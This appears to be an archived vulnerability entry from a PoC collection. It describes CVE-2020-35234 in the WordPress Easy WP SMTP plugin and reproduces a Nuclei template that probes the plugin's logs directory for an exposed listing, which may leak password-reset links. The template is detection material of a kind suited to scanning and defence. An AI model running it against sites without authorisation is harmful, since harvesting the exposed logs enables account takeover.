---
title: 'wp-easy-wp-smtp-log-exposure: WordPress Easy WP SMTP - Log Exposure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Easy WP SMTP
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-easy-wp-smtp-log-exposure.yaml
biupoc_url: https://poc.biu.life/ti/Lr630GgT6Z4hzzsDl7dYRn86PZipNJpq2WPoQDwNypaKUIKucMWPLWcUHkfT5Ocr5s4163_JIC7_rQ08ERd_SdGjcCCtRZt9N2-Gyy3uKnGkF5QSGw
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-easy-wp-smtp-log-exposure_28659
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-easy-wp-smtp-log-exposure.yaml
- https://patchstack.com/articles/easy-wp-smtp-critical-vulnerability/
- https://blog.detectify.com/best-practices/how-attackers-exploit-the-wordpress-easy-wp-smtp-zero-day/
- https://wpscan.com/vulnerability/5b2ad63d-2ef4-4263-b774-6677867f34fa/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/easy-wp-smtp/easy-wp-smtp-by-sendlayer-230-exposure-of-sensitive-information-via-the-ui
- https://wordpress.org/plugins/easy-wp-smtp/
- https://www.tenable.com/blog/easy-wp-smtp-wordpress-plugin-exploited-in-the-wild
- https://blog.nintechnet.com/critical-0day-vulnerability-fixed-in-wordpress-easy-wp-smtp-plugin/
- https://www.sentinelone.com/vulnerability-database/cve-2020-35234/
---

# wp-easy-wp-smtp-log-exposure: WordPress Easy WP SMTP - Log Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Lr630GgT6Z4hzzsDl7dYRn86PZipNJpq2WPoQDwNypaKUIKucMWPLWcUHkfT5Ocr5s4163_JIC7_rQ08ERd_SdGjcCCtRZt9N2-Gyy3uKnGkF5QSGw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Easy WP SMTP
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detected WordPress Easy WP SMTP plugin debug log file exposed via directory listing, potentially revealing sensitive email contents including password reset links.

## PoC

```yaml
id: wp-easy-wp-smtp-log-exposure

info:
  name: WordPress Easy WP SMTP - Log Exposure
  author: 0x_Akoko
  severity: medium
  description: |
    Detected WordPress Easy WP SMTP plugin debug log file exposed via directory listing, potentially revealing sensitive email contents including password reset links.
  reference:
    - https://blog.nintechnet.com/wordpress-easy-wp-smtp-plugin-fixed-zero-day-vulnerability/
    - https://nvd.nist.gov/vuln/detail/CVE-2020-35234
    - https://wpscan.com/vulnerability/10494
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cve-id: CVE-2020-35234
    cwe-id: CWE-532
  metadata:
    verified: true
    max-request: 1
  tags: wp,wordpress,wp-plugin,easy-wp-smtp,exposure,logs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/easy-wp-smtp/logs/"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Index of", "Parent Directory", "easy-wp-smtp", ".txt")'
        condition: and
# digest: 4a0a0047304502203befb28c202b3b1a25c58dae9a511060f6794cc5c5dfc07925d811f3f82c68ed022100da9d9ad7c7cd887393a9ab009aa4d39d4c2f169b2215e83e0588c94d06912dad:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-easy-wp-smtp-log-exposure-wordpress-easy-wp-smtp-log-exposure.yaml`](../../pocs/2026/2026_wp-easy-wp-smtp-log-exposure-wordpress-easy-wp-smtp-log-exposure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/wordpress-easy-wp-smtp-log-exposure_28659
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-easy-wp-smtp-log-exposure.yaml
- https://patchstack.com/articles/easy-wp-smtp-critical-vulnerability/
- https://blog.detectify.com/best-practices/how-attackers-exploit-the-wordpress-easy-wp-smtp-zero-day/
- https://wpscan.com/vulnerability/5b2ad63d-2ef4-4263-b774-6677867f34fa/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/easy-wp-smtp/easy-wp-smtp-by-sendlayer-230-exposure-of-sensitive-information-via-the-ui
- https://wordpress.org/plugins/easy-wp-smtp/
- https://www.tenable.com/blog/easy-wp-smtp-wordpress-plugin-exploited-in-the-wild
- https://blog.nintechnet.com/critical-0day-vulnerability-fixed-in-wordpress-easy-wp-smtp-plugin/
- https://www.sentinelone.com/vulnerability-database/cve-2020-35234/
